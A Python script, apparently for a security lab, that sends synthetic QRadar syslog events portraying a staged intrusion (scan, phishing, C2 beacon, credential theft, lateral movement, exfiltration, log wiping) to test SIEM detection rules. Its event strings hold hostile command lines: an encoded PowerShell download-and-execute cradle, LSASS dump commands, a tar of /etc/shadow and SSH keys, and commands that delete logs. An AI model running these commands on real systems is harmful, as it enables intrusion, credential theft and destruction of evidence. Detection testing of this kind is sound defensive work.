"""Multi-stage intrusion simulator for a lab QRadar (syslog 514/udp). Authorized lab use only.

    python attack_sim.py --host 10.0.0.5                 # whole chain, ~22 min
    python attack_sim.py --host 10.0.0.5 --stage 4 --speed 4
    python attack_sim.py --dry-run                        # events on stdout, send nothing

Every line uses a QRadar-native DSM format verified to parse on 7.6 CE (2026-09-19):

  host        DSM (log source type)               format                          QIDs seen
  fw-edge     Cisco ASA (41, auto-discovered)     %ASA-4-106023 / 302013 / 302014 Firewall Deny / Session Opened / Closed
  fw-pan      Palo Alto PA Series (206, auto)     PAN-OS 10 TRAFFIC csv           Session Allowed (Firewall Permit)
  DC01 FILE01 Microsoft Windows Security Event     Snare tab format                4625 User Login Failure, 4624 Success,
  WS-FIN-07   Log (12) — pre-created via API       (MSWinEventLog\\t1\\tSecurity...) 4688 / 7045 / 4663 / 1102 / 4719 parse
  srv-app01   Linux OS (11) — auto-discovery       sshd / sudo / useradd / CRON    SSH Login Failed, Accepted Password,
              mis-detects as VMWare: fix type_id                                   Privilege Escalation, User Account Added,
              via API before sending                                               User Added To Group, Cron Command

Windows sources must exist BEFORE events arrive (auto-discovery of Snare needs 25+ lines, and
the first batch lands in "SIM Generic"): POST log_source_management/log_sources with type_id 12,
protocol_type_id 0, identifier = hostname, then POST /api/staged_config/deploy_status
{"type":"INCREMENTAL"}. Coalescing off on all sim sources so eventcount == lines sent.

Rules that fire on CE defaults (enabled out of the box):
  100044 Excessive Firewall Denies from Single Source      stage 1
  100062/100065/100067 Multiple Login Failures ...          stage 4 (4625 spray), stage 5 (ssh)
  100061/100064/100066 Login Failures Followed By Success   stage 5
  100111 Remote Scanner Detected / 100109 Host Port Scan    stage 1
Stages 2/3/6/7/8 produce no offense by themselves on CE — they are the context an analyst
has to pull from Ariel to see the whole chain.

Scenario: 45.142.212.100 scans fw-edge, phishes j.chen on WS-FIN-07 (winword -> powershell -enc),
beacons to C2 185.220.101.4:443, dumps lsass, sprays DC01, moves to FILE01/DC01 as svc_backup
(PsExec), brute-forces then keys into srv-app01, adds user sysadm + cron persistence, logs in to
srv-app01 straight from the C2 IP, exfiltrates D:\\Finance from FILE01 (2.3 GB to C2), then clears
DC01 audit logs and wipes /var/log on srv-app01.
"""
from __future__ import annotations

import argparse
import base64
import datetime as dt
import ipaddress
import itertools
import os
import random
import re
import socket
import sys
import time

ATTACKER = "45.142.212.100"
C2 = "185.220.101.4"
DC01, FILE01, WS, SRV = "10.10.1.10", "10.10.1.20", "10.10.20.57", "10.10.2.15"
FW_PUBLIC = "203.0.113.5"

ARGS: argparse.Namespace
_sock: socket.socket | None = None  # real sends only; never opened for --dry-run
_dest: tuple | None = None
_counter = itertools.count(10001)
_lines_total = 0
_lines_by_host: dict[str, int] = {}
_scenario_ms = 0  # scenario clock; advances in dry-run too, so previews match a real run
_t0: dt.datetime | None = None  # wall time of scenario t=0; log stamps are _t0 + scenario
_reported_mark = 0  # last 30s progress tick already printed
_stop = False
_beacon: "_Beacon | None" = None  # set only while the full chain is driving C2 heartbeats

# BSD syslog and Snare require English month and weekday names. strftime("%b")/%a
# follow LC_TIME, which would make QRadar drop the line. Keep the zero-padded day
# the 7.6 CE DSMs were verified against.
_MONTHS = ("Jan", "Feb", "Mar", "Apr", "May", "Jun", "Jul", "Aug", "Sep", "Oct", "Nov", "Dec")
_WEEKDAYS = ("Mon", "Tue", "Wed", "Thu", "Fri", "Sat", "Sun")
_HOST_RE = re.compile(r"^<\d{1,3}>(" + "|".join(_MONTHS) + r") \d{2} \d{2}:\d{2}:\d{2} (\S+)")


class _Fail(Exception):
    """Run error already phrased for stderr. Never a traceback."""


class _Closed(Exception):
    """Stdout was closed while a dry-run was writing events."""


def _format_ts(when: dt.datetime) -> str:
    return f"{_MONTHS[when.month - 1]} {when.day:02d} {when:%H:%M:%S}"


def _format_snare_ts(when: dt.datetime) -> str:
    return f"{_WEEKDAYS[when.weekday()]} {_format_ts(when)} {when:%Y}"


def _event_time() -> dt.datetime:
    """Wall time at the start of the run, plus the scenario offset.

    A faster --speed and a dry-run then keep the same gaps a speed-1 send has,
    so a preview can be replayed and a heartbeat still reads as 60 seconds.
    """
    base = _t0 if _t0 is not None else dt.datetime.now()
    return base + dt.timedelta(milliseconds=_scenario_ms)


def _ts() -> str:
    return _format_ts(_event_time())


def _snare_ts() -> str:
    return _format_snare_ts(_event_time())


def _status(msg: str) -> None:
    print(msg, file=sys.stderr, flush=True)


def _host_of(line: str) -> str:
    match = _HOST_RE.match(line)
    if not match:
        raise _Fail("internal error: syslog line has no host prefix")
    return match.group(2)


def send(line: str) -> None:
    global _lines_total, _stop
    if "\n" in line or "\r" in line:
        raise _Fail("internal error: syslog line contains a newline")
    host = _host_of(line)  # reject a bad line before it is sent
    try:
        payload = line.encode("ascii")
    except UnicodeEncodeError:
        raise _Fail("internal error: syslog line is not ASCII") from None
    if ARGS.dry_run:
        try:
            sys.stdout.write(line + "\n")
            sys.stdout.flush()
        except OSError as exc:  # BrokenPipeError on POSIX; EINVAL on Windows
            _stop = True
            raise _Closed() from exc
    else:
        if _sock is None or _dest is None:
            raise _Fail("internal error: socket is not open")
        try:
            _sock.sendto(payload, _dest)
        except OSError as exc:
            raise _Fail(f"send failed: {exc}") from None
    _lines_total += 1
    _lines_by_host[host] = _lines_by_host.get(host, 0) + 1


def _print_summary() -> None:
    """Lines per log source host, to compare with QRadar's per-log-source eventcount."""
    per_host = ", ".join(f"{h}={c}" for h, c in sorted(_lines_by_host.items())) or "none"
    _status(f"lines: {_lines_total} total; per host: {per_host}")


def _note_progress() -> None:
    """One stderr line each 30 scenario seconds, during a live send only."""
    global _reported_mark
    if ARGS.dry_run or _stop:
        return
    mark = _scenario_ms // 30_000
    while _reported_mark < mark:
        _reported_mark += 1
        _status(f"[{_reported_mark * 30:6.0f}s] {_lines_total} lines")


def _sleep_for(delta_ms: int) -> None:
    """Advance the scenario clock. Sleep only when packets are actually being sent."""
    global _scenario_ms
    if delta_ms <= 0 or _stop:
        return
    target_ms = _scenario_ms + delta_ms
    while _scenario_ms < target_ms:
        # Stop at each 30s mark so a long gap still prints progress while it waits.
        step = min(target_ms, (_scenario_ms // 30_000 + 1) * 30_000) - _scenario_ms
        if not ARGS.dry_run:
            time.sleep((step / 1000) / ARGS.speed)
        _scenario_ms += step
        _note_progress()


def pause(seconds: float) -> None:
    """Gap between events. While the C2 beacon is running, this also emits heartbeats
    that fall inside the gap, in scenario order, on this same thread."""
    if _stop or seconds <= 0:
        return
    delta_ms = int(round(seconds * 1000))
    if _beacon is not None:
        _beacon.advance_ms(delta_ms)
    else:
        _sleep_for(delta_ms)


def _clock() -> str:
    return f"{_scenario_ms / 1000:6.0f}s"


# ── formats ──────────────────────────────────────────────────────────────

def asa_deny(src: str, sport: int, dst: str, dport: int, proto: str = "tcp") -> str:
    return (f"<166>{_ts()} fw-edge %ASA-4-106023: Deny {proto} src outside:{src}/{sport} "
            f"dst inside:{dst}/{dport} by access-group \"outside_in\" [0x0, 0x0]")


def asa_built(inside_ip: str, inside_port: int, outside_ip: str, outside_port: int, conn: int) -> str:
    return (f"<166>{_ts()} fw-edge %ASA-6-302013: Built outbound TCP connection {conn} for "
            f"outside:{outside_ip}/{outside_port} ({outside_ip}/{outside_port}) to "
            f"inside:{inside_ip}/{inside_port} ({FW_PUBLIC}/{inside_port})")


def asa_teardown(inside_ip: str, inside_port: int, outside_ip: str, outside_port: int, conn: int,
                 nbytes: int, duration: str = "0:00:02") -> str:
    return (f"<166>{_ts()} fw-edge %ASA-6-302014: Teardown TCP connection {conn} for "
            f"outside:{outside_ip}/{outside_port} to inside:{inside_ip}/{inside_port} "
            f"duration {duration} bytes {nbytes} TCP FINs")


def pan_traffic(src: str, dst: str, dport: int, user: str, app: str, sent: int, recv: int) -> str:
    when = _event_time()
    now = f"{when:%Y/%m/%d %H:%M:%S}"
    n = next(_counter)
    return (f"<14>{_ts()} fw-pan 1,{now},001901000123,TRAFFIC,end,2049,{now},{src},{dst},{FW_PUBLIC},{dst},"
            f"allow-out,corp\\{user},,{app},vsys1,trust,untrust,ethernet1/2,ethernet1/1,default,{now},"
            f"{n},1,{random.randint(49152, 65535)},{dport},{random.randint(1024, 65535)},{dport},0x400053,tcp,allow,"
            f"{sent + recv},{sent},{recv},{max(3, (sent + recv) // 1400)},{now},{random.randint(1, 120)},any,0,{n},"
            f"0x0,10.0.0.0-10.255.255.255,Netherlands,0,{max(2, sent // 1400)},{max(1, recv // 1400)},tcp-fin,0,0,0,0,,fw-pan,"
            f"from-policy,,,0,,0,,N/A,0,0,0,0")


def win(host: str, eid: int, audit: str, category: str, desc: str) -> str:
    n = next(_counter)
    return (f"<13>{_ts()} {host} MSWinEventLog\t1\tSecurity\t{n}\t{_snare_ts()}\t{eid}\t"
            f"Microsoft-Windows-Security-Auditing\tN/A\tN/A\t{audit}\t{host}\t{category}\t\t{desc}\t{n}")


def w4624(host: str, user: str, src_ip: str, logon_type: int, ws: str, sid: str = "S-1-5-21-1-2-3-1105") -> str:
    return win(host, 4624, "Success Audit", "Logon",
               f"An account was successfully logged on.    Subject:   Security ID:  S-1-0-0   Account Name:  -   "
               f"Account Domain:  -   Logon ID:  0x0    Logon Type:   {logon_type}    New Logon:   Security ID:  {sid}   "
               f"Account Name:  {user}   Account Domain:  CORP   Logon ID:  0x{random.randint(0x10000, 0xFFFFF):X}   "
               f"Logon GUID:  {{00000000-0000-0000-0000-000000000000}}    Process Information:   Process ID:  0x0   "
               f"Process Name:  -    Network Information:   Workstation Name: {ws}   Source Network Address: {src_ip}   "
               f"Source Port:  {random.randint(49152, 65535)}    "
               f"Detailed Authentication Information:   Logon Process:  NtLmSsp    "
               f"Authentication Package: NTLM   Transited Services: -   Package Name (NTLM only): NTLM V2   Key Length:  128")


def w4625(host: str, user: str, src_ip: str, ws: str) -> str:
    return win(host, 4625, "Failure Audit", "Logon",
               f"An account failed to log on.    Subject:   Security ID:  S-1-0-0   Account Name:  -   "
               f"Account Domain:  -   "
               f"Logon ID:  0x0    Logon Type:   3    Account For Which Logon Failed:   Security ID:  S-1-0-0   "
               f"Account Name:  {user}   Account Domain:  CORP    Failure Information:   "
               f"Failure Reason:  Unknown user name or bad password.   "
               f"Status:   0xC000006D   Sub Status:  0xC000006A    Process Information:   Caller Process ID: 0x0   "
               f"Caller Process Name: -    "
               f"Network Information:   Workstation Name: {ws}   Source Network Address: {src_ip}   "
               f"Source Port:  {random.randint(49152, 65535)}    "
               f"Detailed Authentication Information:   Logon Process:  NtLmSsp    Authentication Package: NTLM   "
               f"Transited Services: -   "
               f"Package Name (NTLM only): -   Key Length:  0")


def w4688(host: str, user: str, proc: str, parent: str, cmdline: str) -> str:
    return win(host, 4688, "Success Audit", "Process Creation",
               f"A new process has been created.    Creator Subject:   Security ID:  S-1-5-21-1-2-3-1201   "
               f"Account Name:  {user}   "
               f"Account Domain:  CORP   Logon ID:  0x5A2F1    Target Subject:   Security ID:  S-1-0-0   Account Name:  -   "
               f"Account Domain:  -   Logon ID:  0x0    Process Information:   "
               f"New Process ID:  0x{random.randint(0x1000, 0x9FFF):x}   "
               f"New Process Name:  {proc}   Token Elevation Type:  %%1938   Mandatory Label:  S-1-16-8192   "
               f"Creator Process ID:  0x{random.randint(0x100, 0xFFF):x}   Creator Process Name:  {parent}   "
               f"Process Command Line:  {cmdline}")


def w4672(host: str, user: str) -> str:
    return win(host, 4672, "Success Audit", "Special Logon",
               f"Special privileges assigned to new logon.    Subject:   Security ID:  S-1-5-21-1-2-3-1105   "
               f"Account Name:  {user}   "
               f"Account Domain:  CORP   Logon ID:  0x3E7A1    Privileges:  SeSecurityPrivilege   SeBackupPrivilege   "
               f"SeRestorePrivilege   "
               f"SeTakeOwnershipPrivilege   SeDebugPrivilege   SeSystemEnvironmentPrivilege   SeLoadDriverPrivilege   "
               f"SeImpersonatePrivilege")


def w7045(host: str, svc: str, path: str) -> str:
    return win(host, 7045, "Success Audit", "Service Control Manager",
               f"A service was installed in the system.    Service Name:  {svc}   Service File Name:  {path}   "
               f"Service Type:  user mode service   Service Start Type:  demand start   Service Account:  LocalSystem")


def w4663(host: str, user: str, path: str, proc: str) -> str:
    return win(host, 4663, "Success Audit", "File System",
               f"An attempt was made to access an object.    Subject:   Security ID:  S-1-5-21-1-2-3-1105   "
               f"Account Name:  {user}   "
               f"Account Domain:  CORP   Logon ID:  0x3E7A1    Object:   Object Server:  Security   Object Type:  File   "
               f"Object Name:  {path}   Handle ID:  0x{random.randint(0x100, 0xFFF):x}   Resource Attributes:  -    "
               f"Process Information:   Process ID:  0x2a0   Process Name:  {proc}    Access Request Information:   "
               f"Accesses:  ReadData (or ListDirectory)   Access Mask:  0x1")


def w1102(host: str, user: str) -> str:
    return win(host, 1102, "Success Audit", "Log clear",
               f"The audit log was cleared.    Subject:   Security ID:  S-1-5-21-1-2-3-1105   Account Name:  {user}   "
               f"Domain Name:  CORP   Logon ID:  0x3E7A1")


def w4719(host: str, user: str) -> str:
    return win(host, 4719, "Success Audit", "Audit Policy Change",
               f"System audit policy was changed.    Subject:   Security ID:  S-1-5-21-1-2-3-1105   Account Name:  {user}   "
               f"Account Domain:  CORP   Logon ID:  0x3E7A1    Audit Policy Change:   Category:  Logon/Logoff   "
               f"Subcategory:  Logon   "
               f"Subcategory GUID:  {{0cce9215-69ae-11d9-bed3-505054503030}}   Changes:  Success removed, Failure removed")


def linux(host: str, pri: int, prog: str, msg: str) -> str:
    return f"<{pri}>{_ts()} {host} {prog}: {msg}"


def sshd(host: str, msg: str) -> str:
    return linux(host, 38, f"sshd[{random.randint(3000, 9999)}]", msg)


# ── stages ───────────────────────────────────────────────────────────────

def stage1_recon() -> None:
    """External nmap -T4 of the perimeter: 118 ports x 4 sweeps (472 denies) against DC01, ASA denies all.

    CE thresholds: Excessive Firewall Denies from Single Source = 400 denies / 5 min same src;
    Host Port Scan Detected by Remote Host = 60+ distinct dst ports same src / 4 min."""
    ports = sorted({21, 22, 23, 25, 53, 80, 110, 111, 135, 139, 143, 443, 445, 465, 587, 993, 995, 1433, 1521, 2049,
                    3306, 3389, 4443, 5432, 5900, 5985, 5986, 6379, 7001, 8000, 8080, 8443, 8888, 9200, 9300, 10000,
                    27017, 50000, 47001, 49152, 4444, 1080, 8009, 8081, 8181, 9090, 9443, 10443} | set(range(8000, 8072)))
    for sweep in range(4):
        for i, p in enumerate(ports):
            send(asa_deny(ATTACKER, 40000 + sweep * 1000 + i, DC01, p))
            pause(0.35)
        pause(5)


def stage2_initial_access() -> None:
    """j.chen opens the invoice .docm on WS-FIN-07; macro spawns encoded PowerShell."""
    send(w4624("WS-FIN-07", "j.chen", "127.0.0.1", 2, "WS-FIN-07", "S-1-5-21-1-2-3-1201"))
    pause(20)
    send(w4688("WS-FIN-07", "j.chen", r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
               r"C:\Windows\explorer.exe",
               r'"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE" '
               r'/n "C:\Users\j.chen\Downloads\Invoice_Q3_2026.docm"'))
    pause(35)
    enc = base64.b64encode("IEX (New-Object Net.WebClient).DownloadString('https://cdn-static-update.com/u/ld.ps1')"
                           .encode("utf-16-le")).decode()
    send(w4688("WS-FIN-07", "j.chen", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
               r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE", f"powershell.exe -nop -w hidden -enc {enc}"))
    pause(3)
    send(pan_traffic(WS, C2, 443, "j.chen", "ssl", 1180, 48210))  # stager download
    pause(4)
    send(w4688("WS-FIN-07", "j.chen", r"C:\Windows\System32\rundll32.exe",
               r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
               r"rundll32.exe C:\Users\j.chen\AppData\Roaming\Microsoft\Windows\Themes\theme.dll,DllRegisterServer"))


def _beacon_up(i: int) -> None:
    send(asa_built(WS, 52000 + i, C2, 443, 700000 + i))


def _beacon_down(i: int) -> None:
    send(asa_teardown(WS, 52000 + i, C2, 443, 700000 + i, 1380 + (i % 3) * 16))
    send(pan_traffic(WS, C2, 443, "j.chen", "ssl", 612, 768))


def beacon_loop(count: int = 20) -> None:
    """C2 heartbeat WS-FIN-07 -> 185.220.101.4:443 every 60s, tiny regular payloads."""
    for i in range(count):
        if _stop:
            return
        _beacon_up(i)
        pause(2)
        if _stop:
            return
        _beacon_down(i)
        pause(60)


class _Beacon:
    """Heartbeats scheduled on the scenario clock.

    A side thread made --dry-run emit all 20 beacons at once (and tear lines
    against stage banners) while a real run killed the thread early. Driving
    them from pause() emits the same events in both modes, and the summary
    cannot race ahead of the last send.
    """

    def __init__(self, count: int = 20) -> None:
        self.origin = _scenario_ms
        self.idx = 0
        plan: list[tuple[int, str, int]] = []
        offset = 0
        for i in range(count):
            plan.append((offset, "up", i))
            offset += 2000
            plan.append((offset, "down", i))
            offset += 60000
        self.plan = plan

    def start(self) -> None:
        self._run_until(self.origin)  # first heartbeat is immediate

    def advance_ms(self, delta_ms: int) -> None:
        self._run_until(_scenario_ms + delta_ms)

    def _run_until(self, target_ms: int) -> None:
        while self.idx < len(self.plan) and not _stop:
            at = self.origin + self.plan[self.idx][0]
            if at > target_ms:
                break
            _sleep_for(at - _scenario_ms)
            if _stop:
                return
            _, kind, i = self.plan[self.idx]
            self.idx += 1
            if kind == "up":
                _beacon_up(i)
            else:
                _beacon_down(i)
        if not _stop:
            _sleep_for(target_ms - _scenario_ms)


def stage4_credentials() -> None:
    """LSASS dump on the workstation, then a password spray against DC01."""
    send(w4688("WS-FIN-07", "j.chen", r"C:\Users\j.chen\AppData\Local\Temp\pd.exe",
               r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
               r"pd.exe -accepteula -ma lsass.exe C:\Users\j.chen\AppData\Local\Temp\ls.dmp"))
    pause(15)
    send(w4688("WS-FIN-07", "j.chen", r"C:\Windows\System32\rundll32.exe",
               r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
               r"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 712 C:\Users\j.chen\AppData\Local\Temp\l2.dmp full"))
    pause(30)
    users = ["administrator", "svc_backup", "svc_sql", "it.admin", "m.zhang", "l.wang", "h.liu", "backup",
             "helpdesk", "finance.share", "svc_scan", "sysadmin", "j.chen", "r.zhou", "svc_ad"]
    for _ in range(3):
        for u in users:
            send(w4625("DC01", u, WS, "WS-FIN-07"))
            pause(0.8)
        pause(10)
    pause(5)
    send(w4624("DC01", "svc_backup", WS, 3, "WS-FIN-07"))  # spray hit


def stage5_lateral() -> None:
    """svc_backup (PsExec) onto FILE01 and DC01; ssh brute-force then key login on srv-app01."""
    for host, ip in (("FILE01", FILE01), ("DC01", DC01)):
        send(w4624(host, "svc_backup", WS, 3, "WS-FIN-07"))
        send(w4672(host, "svc_backup"))
        pause(4)
        send(w7045(host, "PSEXESVC", r"%SystemRoot%\PSEXESVC.exe"))
        pause(3)
        send(w4688(host, "svc_backup", r"C:\Windows\System32\cmd.exe", r"C:\Windows\PSEXESVC.exe",
                   "cmd.exe /c whoami /all && net group \"Domain Admins\" /domain"))
        send(pan_traffic(WS, ip, 445, "svc_backup", "msrpc", 24100, 18800))
        pause(25)
    for i in range(8):
        send(sshd("srv-app01", f"Failed password for deploy from {WS} port {41000 + i} ssh2"))
        pause(2.5)
    pause(6)
    send(sshd("srv-app01", f"Accepted publickey for deploy from {WS} port 41010 ssh2: "
                           f"RSA SHA256:q7Fz0m3k9pXvR2wLbT8nYc4sHd6jKe1aGf5oUi0Zx3A"))
    send(pan_traffic(WS, SRV, 22, "j.chen", "ssh", 9800, 14200))


def stage6_persistence() -> None:
    """Root via sudo, new sysadm account in sudo group, cron backdoor, then C2 IP logs straight in."""
    send(linux("srv-app01", 86, "sudo", "  deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/bin/bash"))
    pause(8)
    send(linux("srv-app01", 86, "useradd[4021]", "new user: name=sysadm, UID=1002, GID=1002, home=/home/sysadm, shell=/bin/bash"))
    pause(3)
    send(linux("srv-app01", 86, "usermod[4030]", "add 'sysadm' to group 'sudo'"))
    send(linux("srv-app01", 86, "passwd[4033]", "pam_unix(passwd:chauthtok): password changed for sysadm"))
    pause(5)
    send(linux("srv-app01", 78, "CRON[4100]", "(root) CMD (/usr/local/bin/.cache/update.sh >/dev/null 2>&1)"))
    send(linux("srv-app01", 86, "sudo", "  deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/crontab -e"))
    pause(40)
    send(asa_built(SRV, 22, C2, 40111, 800001))
    send(sshd("srv-app01", f"Accepted password for sysadm from {C2} port 40111 ssh2"))
    send(linux("srv-app01", 86, "sudo", "   sysadm : TTY=pts/1 ; PWD=/home/sysadm ; USER=root ; "
                                        "COMMAND=/usr/bin/tar czf /tmp/.k.tgz /etc/shadow /root/.ssh"))


def stage7_exfil() -> None:
    """robocopy over the Finance share, then 2.3 GB to the C2 over 443, plus an SSH tunnel to the attacker."""
    files = ["Q3_payroll.xlsx", "board_minutes_2026-08.docx", "M&A_targets_draft.pptx", "bank_tokens.csv",
             "employee_master.xlsx", "vendor_contracts.zip", "tax_2025.pdf", "salary_bands.xlsx"]
    for i in range(24):
        send(w4663("FILE01", "svc_backup", rf"D:\Finance\2026\{files[i % len(files)]}", r"C:\Windows\System32\robocopy.exe"))
        pause(1.5)
    pause(10)
    for i in range(6):
        conn = 900000 + i
        send(asa_built(FILE01, 60000 + i, C2, 443, conn))
        pause(3)
        send(asa_teardown(FILE01, 60000 + i, C2, 443, conn, 391_000_000 + i * 2_400_000, "0:06:40"))
        send(pan_traffic(FILE01, C2, 443, "svc_backup", "ssl", 391_000_000 + i * 2_400_000, 152_000))
        pause(20)
    send(asa_built(WS, 53210, ATTACKER, 22, 900100))
    send(pan_traffic(WS, ATTACKER, 22, "j.chen", "ssh", 44_800, 12_100))


def stage8_antiforensics() -> None:
    """Audit log cleared on DC01, audit policy gutted, /var/log wiped on srv-app01."""
    send(w4719("DC01", "svc_backup"))
    pause(5)
    send(w1102("DC01", "svc_backup"))
    pause(8)
    send(linux("srv-app01", 86, "sudo", "   sysadm : TTY=pts/1 ; PWD=/home/sysadm ; USER=root ; "
                                        "COMMAND=/bin/rm -rf /var/log/auth.log /var/log/secure /var/log/wtmp "
                                        "/root/.bash_history"))
    send(linux("srv-app01", 86, "sudo", "   sysadm : TTY=pts/1 ; PWD=/home/sysadm ; USER=root ; "
                                        "COMMAND=/usr/bin/systemctl stop rsyslog"))


ATTACKER_B = "91.240.118.66"   # second, unrelated actor (Bulgaria-based scanner range)
WEB01 = "10.10.30.9"           # DMZ web host, distinct target subnet
ROGUE = "10.10.20.99"          # rogue internal host doing the RDP spray


def stage9_incident_b() -> None:
    """A SECOND, unrelated incident so the box isn't a single chain: 91.240.118.66 scans the DMZ,
    SSH-brute-forces srv-app01 (oracle) then keys in, and a rogue internal host RDP-sprays DC01
    admin accounts. Reuses only DSM formats already proven to parse; distinct actors => new offenses:
      Excessive Firewall Denies from Single Source (91.240.118.66), Multiple Login Failures from the
      Same Source + Login Failures Followed By Success (oracle@srv-app01), Multiple Login Failures to
      the Same Destination (DC01)."""
    ports = sorted({21, 22, 23, 80, 443, 445, 1433, 3306, 3389, 5432, 6379, 8080, 8443, 9200}
                   | set(range(9000, 9090)))
    for sweep in range(4):
        for i, p in enumerate(ports):
            send(asa_deny(ATTACKER_B, 45000 + sweep * 1000 + i, WEB01, p))
            pause(0.3)
        pause(4)
    pause(8)
    for i in range(12):
        send(sshd("srv-app01", f"Failed password for oracle from {ATTACKER_B} port {52000 + i} ssh2"))
        pause(2)
    pause(5)
    send(asa_built(SRV, 22, ATTACKER_B, 52020, 900500))
    send(sshd("srv-app01", f"Accepted password for oracle from {ATTACKER_B} port 52020 ssh2"))
    pause(6)
    for user in ("administrator", "backup_admin", "sqlsvc", "helpdesk", "svc_scan", "it.admin"):
        for _ in range(3):
            send(w4625("DC01", user, ROGUE, "WS-UNKNOWN"))
            pause(1.2)


STAGES = {
    1: stage1_recon, 2: stage2_initial_access, 4: stage4_credentials,
    5: stage5_lateral, 6: stage6_persistence, 7: stage7_exfil, 8: stage8_antiforensics,
    9: stage9_incident_b,
}
STAGE_LABEL = {
    1: "recon",
    2: "initial access",
    3: "c2 beacon",
    4: "credentials",
    5: "lateral",
    6: "persistence",
    7: "exfil",
    8: "anti-forensics",
    9: "incident b",
}
GAPS = {1: 90, 2: 60, 4: 60, 5: 60, 6: 90, 7: 30}  # seconds between stages (real, before --speed)


def _positive_float(value: str) -> float:
    try:
        x = float(value)
    except ValueError:
        raise argparse.ArgumentTypeError(f"must be a number > 0, got {value!r}") from None
    if not x > 0:  # also rejects nan
        raise argparse.ArgumentTypeError(f"must be > 0, got {value}")
    return x


def _port(value: str) -> int:
    try:
        x = int(value)
    except ValueError:
        raise argparse.ArgumentTypeError(f"must be an integer 1-65535, got {value!r}") from None
    if not 1 <= x <= 65535:
        raise argparse.ArgumentTypeError(f"must be 1-65535, got {x}")
    return x


def _host(value: str) -> str:
    if not value or value.strip() != value:
        raise argparse.ArgumentTypeError(
            f"host must be an address or hostname without spaces, got {value!r}"
        )
    return value


def _parser() -> argparse.ArgumentParser:
    epilog = "stages (omit --stage to run them in order; 3 also runs after stage 2):\n" + "\n".join(
        f"  {n}  {STAGE_LABEL[n]}" for n in range(1, 10)
    )
    ap = argparse.ArgumentParser(
        description=__doc__.split("\n")[0],
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=epilog,
    )
    ap.add_argument("--host", type=_host, help="collector address; required unless --dry-run")
    ap.add_argument("--port", type=_port, default=514, help="UDP port 1-65535 (default: 514)")
    ap.add_argument("--stage", type=int, choices=sorted({*STAGES, 3}),
                    help="run one stage; omit for the full chain")
    ap.add_argument("--speed", type=_positive_float, default=1.0, help="divide every pause by SPEED (default: 1)")
    ap.add_argument("--dry-run", action="store_true", help="write events to stdout and send nothing")
    return ap


def _reset() -> None:
    global _sock, _dest, _counter, _lines_total, _lines_by_host
    global _scenario_ms, _t0, _reported_mark, _stop, _beacon
    if _sock is not None:
        _sock.close()
        _sock = None
    _dest = None
    _counter = itertools.count(10001)
    _lines_total = 0
    _lines_by_host = {}
    _scenario_ms = 0
    _t0 = None
    _reported_mark = 0
    _stop = False
    _beacon = None


def _typed_endpoint() -> str:
    host, port = ARGS.host, ARGS.port
    literal = host[1:-1] if host.startswith("[") and host.endswith("]") else host
    if ":" in literal:
        return f"[{literal}]:{port}/udp"
    return f"{host}:{port}/udp"


def _open_destination() -> None:
    """Resolve and open the UDP socket before any event is generated."""
    global _sock, _dest
    host = ARGS.host
    literal = host[1:-1] if host.startswith("[") and host.endswith("]") else host
    family = socket.AF_UNSPEC
    try:
        parsed: ipaddress.IPv4Address | ipaddress.IPv6Address | None = ipaddress.ip_address(literal)
    except ValueError:
        parsed = None
    else:
        family = socket.AF_INET6 if isinstance(parsed, ipaddress.IPv6Address) else socket.AF_INET
    try:
        infos = socket.getaddrinfo(literal, ARGS.port, family, socket.SOCK_DGRAM)
    except socket.gaierror as exc:
        raise _Fail(f"cannot resolve {host}:{ARGS.port}: {exc}") from None
    if parsed is None:
        v4 = [info for info in infos if info[0] == socket.AF_INET]
        if v4:
            infos = v4
    if not infos:
        raise _Fail(f"cannot resolve {host}:{ARGS.port}")
    fam, socktype, proto, _, sockaddr = infos[0]
    _sock = socket.socket(fam, socktype, proto)
    _dest = sockaddr


def _announce() -> None:
    if ARGS.dry_run:
        if ARGS.host:
            _status(f"dry-run: stdout only, not sending to {_typed_endpoint()}")
        else:
            _status("dry-run: stdout only, nothing sent")
        return
    if _dest is None:
        raise _Fail("internal error: destination is not resolved")
    ip, port = _dest[0], _dest[1]
    shown = f"[{ip}]:{port}/udp" if ":" in ip else f"{ip}:{port}/udp"
    _status(f"sending {shown}")


def _silence_stdout() -> None:
    """Point fd 1 at /dev/null so a closed pipe does not raise again at shutdown."""
    try:
        fd = sys.stdout.fileno()
    except (AttributeError, ValueError, OSError):
        fd = 1
    try:
        null_fd = os.open(os.devnull, os.O_WRONLY)
    except OSError:
        return
    try:
        os.dup2(null_fd, fd)
    except OSError:
        pass
    finally:
        os.close(null_fd)


def _run() -> None:
    global _beacon
    if ARGS.stage == 3:
        _status(f"[{_clock()}] stage 3: {STAGE_LABEL[3]}")
        beacon_loop()
    elif ARGS.stage:
        _status(f"[{_clock()}] stage {ARGS.stage}: {STAGE_LABEL[ARGS.stage]}")
        STAGES[ARGS.stage]()
    else:
        for n, fn in STAGES.items():
            if _stop:
                return
            _status(f"[{_clock()}] stage {n}: {STAGE_LABEL[n]}")
            fn()
            if _stop:
                return
            if n == 2:  # stage 3 starts after initial access and runs under later stages
                _status(f"[{_clock()}] stage 3: {STAGE_LABEL[3]}")
                _beacon = _Beacon()
                _beacon.start()
                if _stop:
                    return
            pause(GAPS.get(n, 0))
    if not _stop:
        _status(f"[{_clock()}] done")


def main(argv: list[str] | None = None) -> int:
    global ARGS, _stop, _sock, _t0
    _reset()
    ap = _parser()
    ARGS = ap.parse_args(argv)
    if not ARGS.dry_run and not ARGS.host:
        ap.error("pass --host COLLECTOR, or use --dry-run")
    random.seed(7)
    _t0 = dt.datetime.now().replace(microsecond=0)
    code = 0
    try:
        if not ARGS.dry_run:
            _open_destination()
        _announce()
        _run()
    except KeyboardInterrupt:
        _stop = True
        _status("interrupted")
        code = 130
    except _Closed:
        _stop = True
        _silence_stdout()
        _status("stopped: stdout closed")
        code = 0
    except _Fail as exc:
        _stop = True
        _status(str(exc))
        code = 1
    finally:
        try:
            sys.stdout.flush()
        except OSError:
            _silence_stdout()
        _print_summary()
